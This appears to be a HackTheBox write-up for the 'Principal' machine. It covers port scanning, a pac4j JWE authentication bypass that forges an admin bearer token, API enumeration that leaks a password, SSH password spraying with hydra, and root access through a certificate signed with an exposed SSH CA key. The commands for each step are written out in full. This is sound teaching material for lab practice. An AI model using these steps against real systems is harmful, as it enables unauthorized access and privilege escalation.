---
title: "Principal HackTheBox Writeup: pac4j JWE Bypass and SSH CA Escalation"
description: >-
  Principal HackTheBox Medium Linux machine writeup covering a pac4j JWE
  authentication bypass, API enumeration, SSH credential reuse, and SSH CA
  privilege escalation.
icon: linux
layout:
  title:
    visible: true
---

# Principal

{% embed url="https://app.hackthebox.com/machines/principal" %}

{% hint style="warning" %}
**Skills:**

* Port scanning and web application enumeration
* pac4j JWE authentication bypass (CVE-2026-29000)
* Authenticated API enumeration and credential reuse
* SSH certificate authority privilege escalation
{% endhint %}

## Reconnaissance

### Workspace setup

<figure><img src="../../../.gitbook/assets/image (1743).png" alt=""><figcaption></figcaption></figure>

### Port scanning

Start with a full TCP scan to identify exposed services:

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.244.220 -oG allPorts
```
{% endcode %}

The scan identifies SSH on port `22` and HTTP on port `8080`.

<figure><img src="../../../.gitbook/assets/image (1744).png" alt=""><figcaption></figcaption></figure>

Perform a targeted service and version scan:

{% code overflow="wrap" %}
```bash
nmap -sCV -p22,8080 10.129.244.220 -oN targeted
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1745).png" alt=""><figcaption></figcaption></figure>

### Web application analysis

The web application listens on port `8080`.

<figure><img src="../../../.gitbook/assets/image (1746).png" alt=""><figcaption></figcaption></figure>

The application uses pac4j `1.2.0`.

<figure><img src="../../../.gitbook/assets/image (1757).png" alt=""><figcaption></figcaption></figure>

### Authentication bypass

This pac4j version is vulnerable to an authentication bypass using a JWE-wrapped PlainJWT. The issue is tracked as `CVE-2026-29000`.

{% embed url="https://github.com/advisories/GHSA-pm7g-w2cf-q238" %}

<figure><img src="../../../.gitbook/assets/image (1758).png" alt=""><figcaption></figcaption></figure>

Enumerate application paths with Gobuster:

{% code overflow="wrap" %}
```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.244.220:8080/ -t 100
```
{% endcode %}

The dashboard redirects unauthenticated users to the login page.

<figure><img src="../../../.gitbook/assets/image (1759).png" alt=""><figcaption></figcaption></figure>

Loading the dashboard triggers a request to `/api/auth/jwks`, which exposes the public JSON Web Key Set:

{% code overflow="wrap" %}
```json
{
  "keys": [
    {
      "kty": "RSA",
      "e": "AQAB",
      "kid": "enc-key-1",
      "n": "lTh54vtBS1NAWrxAFU1NEZdrVxPeSMhHZ5NpZX-WtBsdWtJRaeeG61iNgYsFUXE9j2MAqmekpnyapD6A9dfSANhSgCF60uAZhnpIkFQVKEZday6ZIxoHpuP9zh2c3a7JrknrTbCPKzX39T6IK8pydccUvRl9zT4E_i6gtoVCUKixFVHnCvBpWJtmn4h3PCPCIOXtbZHAP3Nw7ncbXXNsrO3zmWXl-GQPuXu5-Uoi6mBQbmm0Z0SC07MCEZdFwoqQFC1E6OMN2G-KRwmuf661-uP9kPSXW8l4FutRpk6-LZW5C7gwihAiWyhZLQpjReRuhnUvLbG7I_m2PV0bWWy-Fw"
    }
  ]
}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1760).png" alt=""><figcaption></figcaption></figure>

Use the exposed public key to generate a valid administrator token.

{% embed url="https://codeant.ai/security-research/pac4j-jwt-authentication-bypass-public-key" %}

Use the following proof of concept:

{% embed url="https://github.com/alihussainzada/CVE-2026-29000-Python-PoC-pac4j-JWT-AuthenticationBypass-Poc" %}

Run the proof of concept with the `admin` username and `ROLE_ADMIN` role:

{% code overflow="wrap" %}
```bash
python3 poc.py \
--jwks http://10.129.244.220:8080/api/auth/jwks \
--user admin \
--role ROLE_ADMIN
```
{% endcode %}

The proof of concept returns an administrator bearer token. Store it in a variable before making authenticated requests:

{% code overflow="wrap" %}
```bash
Authorization: Bearer eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMTI4R0NNIiwgImN0eSI6ICJKV1QiLCAia2lkIjogImVuYy1rZXktMSJ9.lJCT27onAw65CfXLmP267X9J_qfpRo2UIvYuncCTHtr-8AWtU8-o9sWrnKastoEdX_8Bo9st4hyu7X5QmsMVHWNm0OAfY1pSZHVBaHKz-QaO5BVLS9jqtVhj-1ijwJMK-XzHhgob4VBt7vdx-Cb2yX3oSlowXBXlYKC7TtjrRe51kLbDPh-O8e-aGVzRImyYjwuVL_Vl7-8B8JxllT-WpFeeggqDJF5e-PcCwdOpEuT5j145mmk0CApINBizadrNdH8RHWcDWXBIZDIU6kgW_jkbl0Bv1LfyhUhH-fCINu3HSz6rXl4dvvJyBsR0fpome4ohwBKU4maAiHv7cKTQMw.MHmcP7rXK251tLqi.Ps5Mgwb01hZw9xloF6RDD4ZQ_pm1LzJzdu7IHaQRpOzmcv5Ft2cQ6o7x1P_Y8bkln1SW7uFIZx-XdLOfrV8kt7YGtIQfYBdqZUKrNvrUSxpJU35Yhthpje2WDA5n5sNIi2rPhVvjA0yrT__8kM2mpG2r-5NiTZuGjzft0c57s26F8NAkZBaTUZhe9zj6_X4yKexHd4KpGsOHLWEaB4Ble-w2Vh8Jnma7hQ6wmcxEtp4s0Mr5qA.80TebO2ixei-OFdj7zV7ww
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1761).png" alt=""><figcaption></figcaption></figure>

### Authenticated API enumeration

Review `static/js/app.js` to identify the exposed API routes:

{% code overflow="wrap" %}
```bash
const API_BASE = '';
const JWKS_ENDPOINT = '/api/auth/jwks';
const AUTH_ENDPOINT = '/api/auth/login';
const DASHBOARD_ENDPOINT = '/api/dashboard';
const USERS_ENDPOINT = '/api/users';
const SETTINGS_ENDPOINT = '/api/settings';
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1762).png" alt=""><figcaption></figcaption></figure>

Use the administrator token to enumerate users. The captured request below calls `/api/users`.

{% code overflow="wrap" %}
```http
curl --path-as-is -i -s -k -X $'GET' \
    -H $'Host: 10.129.244.220:8080' -H $'Authorization: Bearer eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMTI4R0NNIiwgImN0eSI6ICJKV1QiLCAia2lkIjogImVuYy1rZXktMSJ9.lJCT27onAw65CfXLmP267X9J_qfpRo2UIvYuncCTHtr-8AWtU8-o9sWrnKastoEdX_8Bo9st4hyu7X5QmsMVHWNm0OAfY1pSZHVBaHKz-QaO5BVLS9jqtVhj-1ijwJMK-XzHhgob4VBt7vdx-Cb2yX3oSlowXBXlYKC7TtjrRe51kLbDPh-O8e-aGVzRImyYjwuVL_Vl7-8B8JxllT-WpFeeggqDJF5e-PcCwdOpEuT5j145mmk0CApINBizadrNdH8RHWcDWXBIZDIU6kgW_jkbl0Bv1LfyhUhH-fCINu3HSz6rXl4dvvJyBsR0fpome4ohwBKU4maAiHv7cKTQMw.MHmcP7rXK251tLqi.Ps5Mgwb01hZw9xloF6RDD4ZQ_pm1LzJzdu7IHaQRpOzmcv5Ft2cQ6o7x1P_Y8bkln1SW7uFIZx-XdLOfrV8kt7YGtIQfYBdqZUKrNvrUSxpJU35Yhthpje2WDA5n5sNIi2rPhVvjA0yrT__8kM2mpG2r-5NiTZuGjzft0c57s26F8NAkZBaTUZhe9zj6_X4yKexHd4KpGsOHLWEaB4Ble-w2Vh8Jnma7hQ6wmcxEtp4s0Mr5qA.80TebO2ixei-OFdj7zV7ww' -H $'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:157.0) Gecko/20100101 Firefox/157.0' -H $'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' -H $'Accept-Language: en-US,en;q=0.9' -H $'Accept-Encoding: gzip, deflate, br' -H $'Sec-GPC: 1' -H $'Connection: keep-alive' -H $'Upgrade-Insecure-Requests: 1' -H $'Priority: u=0, i' \
    $'http://10.129.244.220:8080/api/users'
```
{% endcode %}

The response lists eight users. The `svc-deploy` account is especially relevant because it handles automated SSH certificate deployments.

<figure><img src="../../../.gitbook/assets/image (1763).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```json
echo '{"users":[{"email":"s.chen@principal-corp.local","username":"admin","note":"","role":"ROLE_ADMIN","active":true,"lastLogin":"2025-12-28T09:15:00Z","id":1,"department":"IT Security","displayName":"Sarah Chen"},{"email":"svc-deploy@principal-corp.local","username":"svc-deploy","note":"Service account for automated deployments via SSH certificate auth.","role":"deployer","active":true,"lastLogin":"2025-12-28T14:32:00Z","id":2,"department":"DevOps","displayName":"Deploy Service"},{"email":"j.thompson@principal-corp.local","username":"jthompson","note":"Team lead - backend services","role":"ROLE_USER","active":true,"lastLogin":"2025-12-27T16:45:00Z","id":3,"department":"Engineering","displayName":"James Thompson"},{"email":"a.morales@principal-corp.local","username":"amorales","note":"Frontend developer","role":"ROLE_USER","active":true,"lastLogin":"2025-12-28T08:20:00Z","id":4,"department":"Engineering","displayName":"Ana Morales"},{"email":"b.wright@principal-corp.local","username":"bwright","note":"Operations manager","role":"ROLE_MANAGER","active":true,"lastLogin":"2025-12-26T11:30:00Z","id":5,"department":"Operations","displayName":"Benjamin Wright"},{"email":"k.kumar@principal-corp.local","username":"kkumar","note":"Security analyst - on leave until Jan 6","role":"ROLE_ADMIN","active":false,"lastLogin":"2025-12-20T10:00:00Z","id":6,"department":"IT Security","displayName":"Kavitha Kumar"},{"email":"m.wilson@principal-corp.local","username":"mwilson","note":"QA engineer","role":"ROLE_USER","active":true,"lastLogin":"2025-12-28T13:10:00Z","id":7,"department":"QA","displayName":"Marcus Wilson"},{"email":"l.zhang@principal-corp.local","username":"lzhang","note":"Engineering director","role":"ROLE_MANAGER","active":true,"lastLogin":"2025-12-28T07:55:00Z","id":8,"department":"Engineering","displayName":"Lisa Zhang"}],"total":8}' | jq | grep username
```
{% endcode %}

> admin\
> svc-deploy\
> jthompson\
> amorales\
> bwright\
> kkumar\
> mwilson\
> lzhang

<figure><img src="../../../.gitbook/assets/image (1764).png" alt=""><figcaption></figcaption></figure>

Next, request the application settings through `/api/settings`.

{% code overflow="wrap" %}
```bash
curl --path-as-is -i -s -k -X $'GET' \
    -H $'Host: 10.129.244.220:8080' -H $'Authorization: Bearer eyJhbGciOiAiUlNBLU9BRVAtMjU2IiwgImVuYyI6ICJBMTI4R0NNIiwgImN0eSI6ICJKV1QiLCAia2lkIjogImVuYy1rZXktMSJ9.lJCT27onAw65CfXLmP267X9J_qfpRo2UIvYuncCTHtr-8AWtU8-o9sWrnKastoEdX_8Bo9st4hyu7X5QmsMVHWNm0OAfY1pSZHVBaHKz-QaO5BVLS9jqtVhj-1ijwJMK-XzHhgob4VBt7vdx-Cb2yX3oSlowXBXlYKC7TtjrRe51kLbDPh-O8e-aGVzRImyYjwuVL_Vl7-8B8JxllT-WpFeeggqDJF5e-PcCwdOpEuT5j145mmk0CApINBizadrNdH8RHWcDWXBIZDIU6kgW_jkbl0Bv1LfyhUhH-fCINu3HSz6rXl4dvvJyBsR0fpome4ohwBKU4maAiHv7cKTQMw.MHmcP7rXK251tLqi.Ps5Mgwb01hZw9xloF6RDD4ZQ_pm1LzJzdu7IHaQRpOzmcv5Ft2cQ6o7x1P_Y8bkln1SW7uFIZx-XdLOfrV8kt7YGtIQfYBdqZUKrNvrUSxpJU35Yhthpje2WDA5n5sNIi2rPhVvjA0yrT__8kM2mpG2r-5NiTZuGjzft0c57s26F8NAkZBaTUZhe9zj6_X4yKexHd4KpGsOHLWEaB4Ble-w2Vh8Jnma7hQ6wmcxEtp4s0Mr5qA.80TebO2ixei-OFdj7zV7ww' -H $'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:157.0) Gecko/20100101 Firefox/157.0' -H $'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' -H $'Accept-Language: en-US,en;q=0.9' -H $'Accept-Encoding: gzip, deflate, br' -H $'Sec-GPC: 1' -H $'Connection: keep-alive' -H $'Upgrade-Insecure-Requests: 1' -H $'Priority: u=0, i' \
    $'http://10.129.244.220:8080/api/settings'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1765).png" alt=""><figcaption></figcaption></figure>

Format the JSON response with `jq` to review the configuration:

{% code overflow="wrap" %}
```bash
echo '{"system":{"applicationName":"Principal Internal Platform","javaVersion":"21.0.10","serverType":"Jetty 12.x (Embedded)","environment":"production","version":"1.2.0"},"security":{"authFramework":"pac4j-jwt","authFrameworkVersion":"6.0.3","jwtAlgorithm":"RS256","jweAlgorithm":"RSA-OAEP-256","jweEncryption":"A128GCM","encryptionKey":"D3pl0y_$$H_Now42!","tokenExpiry":"3600s","sessionManagement":"stateless"},"integrations":[{"status":"connected","lastSync":"2025-12-28T12:00:00Z","name":"GitLab CI/CD"},{"status":"connected","lastSync":"2025-12-28T14:00:00Z","name":"Vault"},{"status":"connected","lastSync":"2025-12-28T14:30:00Z","name":"Prometheus"}],"infrastructure":{"sshCaPath":"/opt/principal/ssh/","notes":"SSH certificate auth configured for automation - see /opt/principal/ssh/ for CA config.","database":"H2 (embedded)","sshCertAuth":"enabled"}}' | jq
```
{% endcode %}

The `encryptionKey` value exposes a reusable password:

* D3pl0y\_\$$H\_Now42!

<figure><img src="../../../.gitbook/assets/image (1766).png" alt=""><figcaption></figcaption></figure>

### SSH access

Test the leaked password against the usernames gathered from the API:

{% code overflow="wrap" %}
```bash
hydra -L users.txt -p 'D3pl0y_$$H_Now42!' ssh://10.129.244.220
```
{% endcode %}

The password is valid for the `svc-deploy` account.

<figure><img src="../../../.gitbook/assets/image (1767).png" alt=""><figcaption></figcaption></figure>

Connect as `svc-deploy` and retrieve the user flag:

<figure><img src="../../../.gitbook/assets/image (1768).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

The `svc-deploy` account belongs to the `deployers` group.

{% code overflow="wrap" %}
```bash
id
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1769).png" alt=""><figcaption></figcaption></figure>

Enumerate files accessible to this group:

{% code overflow="wrap" %}
```bash
find / -group deployers 2>/dev/null
```
{% endcode %}

The group can access the SSH certificate authority material:

> /etc/ssh/sshd\_config.d/60-principal.conf\
> /opt/principal/ssh\
> /opt/principal/ssh/README.txt\
> /opt/principal/ssh/ca

<figure><img src="../../../.gitbook/assets/image (1770).png" alt=""><figcaption></figcaption></figure>

Inspect `/etc/ssh/sshd_config.d/60-principal.conf`:

{% code overflow="wrap" %}
```bash
# Principal machine SSH configuration
PubkeyAuthentication yes
PasswordAuthentication yes
PermitRootLogin prohibit-password
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```
{% endcode %}

`PermitRootLogin prohibit-password` permits root authentication with a key. The accessible CA private key can sign a certificate for the `root` principal.

<figure><img src="../../../.gitbook/assets/image (1771).png" alt=""><figcaption></figcaption></figure>

### Abuse the SSH certificate authority

Generate a temporary key pair:

{% code overflow="wrap" %}
```bash
ssh-keygen -t rsa -b 4096 -f /tmp/id_rsa -N ""
```
{% endcode %}

Sign the public key for the `root` principal with the exposed CA private key:

`-I` sets the certificate identity. `-n` sets the valid principal.

{% code overflow="wrap" %}
```bash
ssh-keygen -s /opt/principal/ssh/ca -I "Exploit" -n root /tmp/id_rsa.pub
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1772).png" alt=""><figcaption></figcaption></figure>

Connect locally as `root` with the signed certificate:

{% code overflow="wrap" %}
```bash
ssh -i /tmp/id_rsa -i /tmp/id_rsa-cert.pub root@localhost

whoami
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1773).png" alt=""><figcaption></figcaption></figure>

Retrieve the root flag:

<figure><img src="../../../.gitbook/assets/image (1774).png" alt=""><figcaption></figcaption></figure>
